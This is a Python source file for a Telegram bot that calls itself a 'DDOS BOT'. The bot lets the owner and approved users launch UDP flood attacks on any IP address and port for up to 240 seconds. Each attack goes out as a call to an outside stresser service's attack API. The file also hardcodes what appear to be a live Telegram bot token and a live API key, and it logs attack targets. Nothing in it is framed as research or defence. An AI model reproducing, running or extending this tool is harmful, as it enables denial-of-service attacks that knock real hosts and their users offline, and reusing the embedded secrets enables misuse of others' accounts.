import telebot
import requests
import datetime
import os
import logging
import time
import threading

# Configure logging
logging.basicConfig(filename='bot.log', level=logging.DEBUG, format='%(asctime)s - %(levelname)s - %(message)s')

# Insert your Telegram bot token here
bot = telebot.TeleBot('6921680287:AAFeMPMcgN-H6-ITV-qGrN4c12UQZMMfsHg')
# Owner and admin user IDs
owner_id = "6281757332"
admin_ids = ["1"]

# API Configuration - WORKING VERSION
API_KEY = "sk_live_2003892d0f07f1bf1dae6fcef33678b73d0fdac68dcf0f3e71f1873de9b2a705"
API_BASE_URL = "https://satellitestress.st/api/v1/attack/start"

# File to store allowed user IDs
USER_FILE = "users.txt"

# Dictionary to store last attack time
user_last_attack = {}

# Function to read user IDs from the file
def read_users():
    try:
        with open(USER_FILE, "r") as file:
            return [line.split()[0] for line in file.readlines()]
    except FileNotFoundError:
        return []

# Read allowed user IDs
allowed_user_ids = read_users()

# Function to log command
def log_command(user_id, target, port, duration):
    try:
        user_info = bot.get_chat(user_id)
        username = "@" + user_info.username if user_info.username else f"UserID: {user_id}"
        
        with open("log.txt", "a") as file:
            file.write(f"[{datetime.datetime.now()}] Username: {username} | Target: {target} | Port: {port} | Time: {duration}\n")
    except:
        pass

# Function to send attack via API
def send_attack_to_api(target, port, duration):
    try:
        url = f"{API_BASE_URL}?key={API_KEY}&host={target}&port={port}&time={duration}&method=UDP-BIG"
        response = requests.get(url, timeout=30)
        
        if response.status_code == 200:
            return True, "✅ Attack successful!"
        else:
            return False, f"❌ API Error: {response.status_code}"
    except Exception as e:
        return False, f"❌ Error: {str(e)}"

# Handler for /attack command
@bot.message_handler(commands=['attack'])
def handle_attack(message):
    user_id = str(message.chat.id)
    
    if user_id == owner_id or user_id in admin_ids or user_id in allowed_user_ids:
        # Cooldown check (60 seconds)
        current_time = time.time()
        last_attack_time = user_last_attack.get(user_id, 0)
        wait_time = 60 - (current_time - last_attack_time)
        
        if wait_time > 0:
            bot.reply_to(message, f"🚫 Wait {wait_time:.0f} seconds before next attack!")
            return
        
        # Parse command
        parts = message.text.split()
        if len(parts) != 4:
            bot.reply_to(message, "⚠️ Usage: /attack <IP> <PORT> <TIME>\nExample: /attack 85.234.91.228 80 60")
            return
        
        target = parts[1]
        port = parts[2]
        
        try:
            time_duration = int(parts[3])
            if time_duration > 240:
                bot.reply_to(message, "❌ Max time is 240 seconds!")
                return
        except:
            bot.reply_to(message, "❌ Time must be a number!")
            return
        
        # Update last attack time
        user_last_attack[user_id] = current_time
        
        # Log command
        log_command(user_id, target, port, time_duration)
        
        # Send response
        bot.reply_to(message, f"🚀 **Attack Initiated!**\n\n🎯 Target: {target}\n🔌 Port: {port}\n⏱️ Time: {time_duration}s\n\n✅ Attack in progress...")
        
        # Send API request
        success, msg = send_attack_to_api(target, port, time_duration)
        time.sleep(2)
        bot.send_message(message.chat.id, msg)
    else:
        bot.reply_to(message, f"🚫 Unauthorized! Contact owner: @Atinnn_00")

# Command to approve users
@bot.message_handler(commands=['approveuser'])
def approve_user(message):
    user_id = str(message.chat.id)
    if user_id == owner_id or user_id in admin_ids:
        parts = message.text.split()
        if len(parts) == 3:
            user_to_approve = parts[1]
            duration = parts[2]
            if user_to_approve not in allowed_user_ids:
                allowed_user_ids.append(user_to_approve)
                with open(USER_FILE, "a") as f:
                    f.write(f"{user_to_approve} {duration}\n")
                bot.reply_to(message, f"✅ User {user_to_approve} approved for {duration}!")
            else:
                bot.reply_to(message, f"❌ User already approved!")
        else:
            bot.reply_to(message, "⚠️ Usage: /approveuser <user_id> <duration>")
    else:
        bot.reply_to(message, "❌ Admin only!")

# Command to remove users
@bot.message_handler(commands=['removeuser'])
def remove_user(message):
    user_id = str(message.chat.id)
    if user_id == owner_id or user_id in admin_ids:
        parts = message.text.split()
        if len(parts) == 2:
            user_to_remove = parts[1]
            if user_to_remove in allowed_user_ids:
                allowed_user_ids.remove(user_to_remove)
                with open(USER_FILE, "w") as f:
                    for uid in allowed_user_ids:
                        f.write(f"{uid}\n")
                bot.reply_to(message, f"✅ User {user_to_remove} removed!")
            else:
                bot.reply_to(message, f"❌ User not found!")
        else:
            bot.reply_to(message, "⚠️ Usage: /removeuser <user_id>")
    else:
        bot.reply_to(message, "❌ Admin only!")

# Command to check info
@bot.message_handler(commands=['myinfo'])
def my_info(message):
    user_id = str(message.chat.id)
    if user_id in allowed_user_ids or user_id == owner_id:
        bot.reply_to(message, f"✅ Approved user!\n⚡ Max attack: 240 seconds\n🔄 Cooldown: 60 seconds")
    else:
        bot.reply_to(message, f"❌ Not approved! Contact @Atinnn_00")

# Start command
@bot.message_handler(commands=['start'])
def start_cmd(message):
    bot.reply_to(message, "🎯 **DDOS BOT READY**\n\nUse /attack <IP> <PORT> <TIME>\nExample: /attack 85.234.91.228 80 60")

# Polling
def start_polling():
    while True:
        try:
            print("✅ Bot is running!")
            bot.polling(none_stop=True, interval=0)
        except Exception as e:
            print(f"Error: {e}")
            time.sleep(5)

if __name__ == "__main__":
    start_polling()